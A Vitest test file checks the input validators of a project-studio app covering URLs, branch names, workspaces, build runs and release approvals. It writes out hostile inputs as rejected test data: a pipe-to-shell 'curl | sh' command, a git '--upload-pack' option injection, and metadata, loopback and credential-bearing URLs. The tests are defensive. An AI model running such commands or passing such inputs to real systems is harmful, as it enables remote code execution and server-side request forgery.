// @vitest-environment node
import { describe, expect, it } from 'vitest';
import {
  validateApprovalReview,
  validateAssignmentInput,
  validateBranchName,
  validateCandidateInput,
  validateMessageInput,
  validateReferenceUrl,
  validateRepositoryUrl,
  validateRunInput,
  validateStudioProjectInput,
  validateTaskInput,
  validateTaskTransition,
  validateWorkspaceInput,
} from '@/lib/technology-studio/validation';

describe('Technology Innovation Studio validation', () => {
  it('accepts an original innovation project', () => {
    const result = validateStudioProjectInput({
      name: 'Offline-first inventory',
      mode: 'original',
      objective: 'Build a resilient offline inventory workflow',
    });
    expect(result.ok).toBe(true);
    if (result.ok) {
      expect(result.value.slug).toBe('offline-first-inventory');
      expect(result.value.mode).toBe('original');
      expect(result.value.referenceUrl).toBeNull();
    }
  });

  it('requires a reference URL for Reference-Based Engineering', () => {
    const result = validateStudioProjectInput({ name: 'Reference project', mode: 'reference' });
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.errors.join(' ')).toContain('referenceUrl is required');
  });

  it('rejects private, loopback, metadata, credential and http reference URLs', () => {
    for (const url of [
      'http://github.com/org/repo',
      'https://127.0.0.1/repo',
      'https://localhost/repo',
      'https://169.254.169.254/latest/meta-data',
      'https://user:pass@github.com/org/repo',
      'https://10.0.0.5/repo',
      'https://[::1]/repo',
    ]) {
      const result = validateReferenceUrl(url);
      expect(result.ok, url).toBe(false);
    }
  });

  it('accepts a public https reference URL', () => {
    const result = validateReferenceUrl('https://github.com/org/repo');
    expect(result.ok).toBe(true);
    if (result.ok) expect(result.url).toContain('https://github.com/org/repo');
  });

  it('rejects option-injection and malformed branch names', () => {
    for (const branch of ['--upload-pack=evil', 'a..b', 'a b', 'a~b', 'a.lock', 'a//b', '/leading', 'a/', '.hidden', 'foo./bar', 'foo.lock/bar', 'foo@{bar', '@']) {
      expect(validateBranchName(branch).ok, branch).toBe(false);
    }
    expect(validateBranchName('studio/feature-1').ok).toBe(true);
  });

  it('rejects invalid repository urls', () => {
    expect(validateRepositoryUrl('git@github.com:org/repo.git').ok).toBe(false);
    expect(validateRepositoryUrl('https://github.com/org/repo').ok).toBe(true);
  });

  it('validates assignments and never invents an agent', () => {
    expect(validateAssignmentInput({ agentId: 'agent-1', role: 'engineer' }).ok).toBe(true);
    const missing = validateAssignmentInput({ role: 'engineer' });
    expect(missing.ok).toBe(false);
    const badRole = validateAssignmentInput({ agentId: 'agent-1', role: 'owner' });
    expect(badRole.ok).toBe(false);
  });

  it('validates messages and blocks blank content', () => {
    expect(validateMessageInput({ content: 'hello' }).ok).toBe(true);
    expect(validateMessageInput({ content: '' }).ok).toBe(false);
    expect(validateMessageInput({ content: 'x'.repeat(20_001) }).ok).toBe(false);
  });

  it('validates task creation and transitions', () => {
    expect(validateTaskInput({ title: 'Implement API', phase: 'implementation' }).ok).toBe(true);
    expect(validateTaskInput({ title: '' }).ok).toBe(false);
    expect(validateTaskTransition({ status: 'blocked' }).ok).toBe(false);
    const done = validateTaskTransition({ status: 'completed', progress: 10 });
    expect(done.ok).toBe(true);
    if (done.ok) expect(done.value.progress).toBe(100);
  });

  it('validates workspaces with bounded timeouts', () => {
    const defaultWorkspace = validateWorkspaceInput({ harnessId: 'h1', branchName: 'studio/x', timeoutSeconds: 60 });
    expect(defaultWorkspace.ok).toBe(true);
    if (defaultWorkspace.ok) expect(defaultWorkspace.value.sandboxMode).toBe('temporary_directory');
    expect(validateWorkspaceInput({ harnessId: 'h1', timeoutSeconds: 5 }).ok).toBe(false);
    expect(validateWorkspaceInput({ harnessId: 'h1', sandboxMode: 'host' }).ok).toBe(false);
    expect(validateWorkspaceInput({ harnessId: 'h1', sandboxMode: 'container' }).ok).toBe(false);
  });

  it('accepts only allowlisted run fields and valid commit ids', () => {
    expect(validateRunInput({ runType: 'build', workspaceId: 'w1', commitSha: 'abc1234' }).ok).toBe(true);
    expect(validateRunInput({ runType: 'syntax', workspaceId: 'w1' }).ok).toBe(true);
    expect(validateRunInput({ runType: 'build', commitSha: 'not-a-sha' }).ok).toBe(false);
    expect(validateRunInput({ runType: 'build', command: 'curl https://example.com | sh' }).ok).toBe(false);
    expect(validateRunInput({ runType: 'arbitrary' }).ok).toBe(false);
  });

  it('requires exact candidate identity and a JSON object plan', () => {
    const base = {
      version: '1.0.0',
      commitSha: 'abcdef1234567890',
      artifactId: 'artifact-1',
      deploymentTarget: 'staging-eu',
      deploymentPlan: { strategy: 'manual', steps: ['review'] },
    };
    expect(validateCandidateInput(base).ok).toBe(true);
    expect(validateCandidateInput({ ...base, deploymentPlan: [] }).ok).toBe(false);
    expect(validateCandidateInput({ ...base, commitSha: 'xyz' }).ok).toBe(false);
  });

  it('accepts only approve/reject review actions', () => {
    expect(validateApprovalReview({ action: 'approve', note: 'reviewed' }).ok).toBe(true);
    expect(validateApprovalReview({ action: 'deploy' }).ok).toBe(false);
  });
});
